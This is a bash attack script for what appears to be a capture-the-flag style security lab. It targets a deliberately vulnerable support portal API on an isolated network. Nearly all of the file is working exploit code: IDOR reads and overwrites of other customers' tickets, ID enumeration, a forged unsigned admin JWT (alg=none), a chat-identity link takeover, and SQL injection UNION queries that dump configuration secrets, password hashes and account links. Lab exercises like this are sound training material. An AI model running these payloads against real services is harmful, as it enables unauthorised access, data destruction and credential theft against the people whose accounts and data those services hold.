#!/usr/bin/env bash
# G07 RAG lab - Kali web attacks against the Werkblick support portal REST API.
# Run from the Kali attacker box on the isolated lab network (10.10.10.0/24).
#
#   Attack 4  Cross-customer data leak (IDOR read)     ./portal_attacks.sh read <ticket_id>
#   Attack 5  Enumeration (id oracle)                  ./portal_attacks.sh enum [max_id]
#   Attack 6  Overwrite / destruction (IDOR write)     ./portal_attacks.sh edit <ticket_id> "<new body>"
#   Attack 8  OAuth / token misuse (JWT alg=none)      ./portal_attacks.sh escalate
#   misc 9    Identity link takeover (login mismatch)  ./portal_attacks.sh hijack <chat_external_user_id>
#   misc 10   Database exfiltration (SQL injection)    ./portal_attacks.sh exfil
#
# You authenticate as an ORDINARY customer (e.g. alice) - the bugs let that
# account reach other customers' tickets. Credentials come from the lab login
# card / lab.env; export them before running:
#
#   export G07_USER=alice
#   export G07_PASS='<alice password>'
#   # optional, defaults shown:
#   export G07_TARGET=http://10.10.10.10:8077
#
set -euo pipefail
TARGET="${G07_TARGET:-http://10.10.10.10:8077}"
: "${G07_USER:?export G07_USER (an ordinary customer login)}"
: "${G07_PASS:?export G07_PASS}"
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT

jstr() { python3 -c 'import json,sys; print(json.dumps(sys.argv[1]))' "$1"; }

meta_csrf() {   # read the CSRF token the portal renders into the page <meta>
  curl -fsS -b "$JAR" -c "$JAR" "$1" | grep -oP '(?<=name="csrf" content=")[^"]+'
}

login() {   # establish a normal authenticated session
  # 1. prime a session + CSRF token (every POST, login included, needs one)
  local pre; pre="$(meta_csrf "$TARGET/support")"
  # 2. authenticate with that token
  curl -fsS -b "$JAR" -c "$JAR" -X POST "$TARGET/support/api/login" \
       -H 'Content-Type: application/json' -H "X-CSRF-Token: $pre" \
       --data "{\"name\":$(jstr "$G07_USER"),\"password\":$(jstr "$G07_PASS")}" >/dev/null \
    || { echo "login failed - check G07_USER / G07_PASS / G07_TARGET" >&2; exit 1; }
}

csrf() { meta_csrf "$TARGET/support/dashboard"; }   # post-login token for writes

case "${1:-}" in
  read)                                   # ---- Attack 4: IDOR read ----
    tid="${2:?usage: read <ticket_id>}"; login
    echo "# GET /support/api/tickets/$tid  (object-level authz removed)"
    curl -fsS -b "$JAR" "$TARGET/support/api/tickets/$tid" | python3 -m json.tool
    ;;
  enum)                                   # ---- Attack 5: enumeration ----
    max="${2:-40}"; login
    echo "# walking ticket ids 1..$max  (200 = exists, 404 = free)"
    printf '%-4s %-5s %s\n' "id" "http" "flag (if any)"
    for tid in $(seq 1 "$max"); do
      code=$(curl -s -o /dev/null -w '%{http_code}' -b "$JAR" "$TARGET/support/api/tickets/$tid")
      [ "$code" = 200 ] || continue
      flag=$(curl -s -b "$JAR" "$TARGET/support/api/tickets/$tid" \
             | grep -oE 'G07\{[^}]+\}' | head -1 || true)
      printf '%-4s %-5s %s\n' "$tid" "$code" "${flag:-}"
    done
    ;;
  edit)                                   # ---- Attack 6: IDOR write ----
    tid="${2:?usage: edit <ticket_id> <body>}"; body="${3:?usage: edit <ticket_id> <body>}"
    login; tok="$(csrf)"
    echo "# POST /support/api/tickets/$tid/edit  (no ownership check)"
    curl -fsS -b "$JAR" -X POST "$TARGET/support/api/tickets/$tid/edit" \
         -H 'Content-Type: application/json' -H "X-CSRF-Token: $tok" \
         --data "{\"body\":$(jstr "$body")}" | python3 -m json.tool
    ;;
  escalate)                               # ---- Attack 8: JWT alg=none ----
    login; tok="$(csrf)"
    mine=$(curl -fsS -b "$JAR" -X POST "$TARGET/support/api/token" \
                -H 'Content-Type: application/json' -H "X-CSRF-Token: $tok" \
           | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])')
    echo "# server issued us a customer token (role=customer):"; echo "  $mine"
    # Forge an UNSIGNED token (alg=none) that claims the admin role.
    forged=$(python3 - <<'PY'
import base64, json
b = lambda d: base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
print(b({"alg": "none", "typ": "JWT"}) + "." + b({"sub": 0, "role": "admin"}) + ".")
PY
)
    echo "# forged admin token (no signature):"; echo "  $forged"
    echo "# GET /support/api/admin/flag with the forged token:"
    curl -fsS -b "$JAR" "$TARGET/support/api/admin/flag" \
         -H "Authorization: Bearer $forged" | python3 -m json.tool
    ;;
  hijack)                                 # ---- misc 9: identity link takeover ----
    ext="${2:?usage: hijack <chat_external_user_id>  (get it from exfil of account_links)}"
    login; tok="$(csrf)"
    echo "# POST /support/api/assistant/link  (binds a chat identity to us, no ownership check)"
    echo "# we are '$G07_USER'; relinking chat user '$ext' to our customer id:"
    curl -fsS -b "$JAR" -X POST "$TARGET/support/api/assistant/link" \
         -H 'Content-Type: application/json' -H "X-CSRF-Token: $tok" \
         --data "{\"external_user_id\":$(jstr "$ext")}" | python3 -m json.tool
    ;;
  exfil)                                  # ---- misc 10: SQL injection DB dump ----
    login
    echo "# GET /support/api/tickets/search?q=...  (q is concatenated into SQL)"
    echo
    echo "## dump the server config table (holds a secret the API never exposes):"
    curl -fsS -b "$JAR" -G "$TARGET/support/api/tickets/search" \
         --data-urlencode "q=' UNION SELECT 1, name, value FROM config -- " \
      | python3 -m json.tool
    echo
    echo "## dump every account's username + password hash:"
    curl -fsS -b "$JAR" -G "$TARGET/support/api/tickets/search" \
         --data-urlencode "q=' UNION SELECT customer_id, username, password_hash FROM customer_accounts -- " \
      | python3 -m json.tool
    echo
    echo "## dump the chat account links (external_user_id -> customer) for the hijack attack:"
    curl -fsS -b "$JAR" -G "$TARGET/support/api/tickets/search" \
         --data-urlencode "q=' UNION SELECT customer_id, provider, external_user_id FROM account_links -- " \
      | python3 -m json.tool
    ;;
  *)
    echo "usage: $0 {read <id> | enum [max] | edit <id> <body> | escalate | hijack <ext_id> | exfil}" >&2
    exit 2 ;;
esac
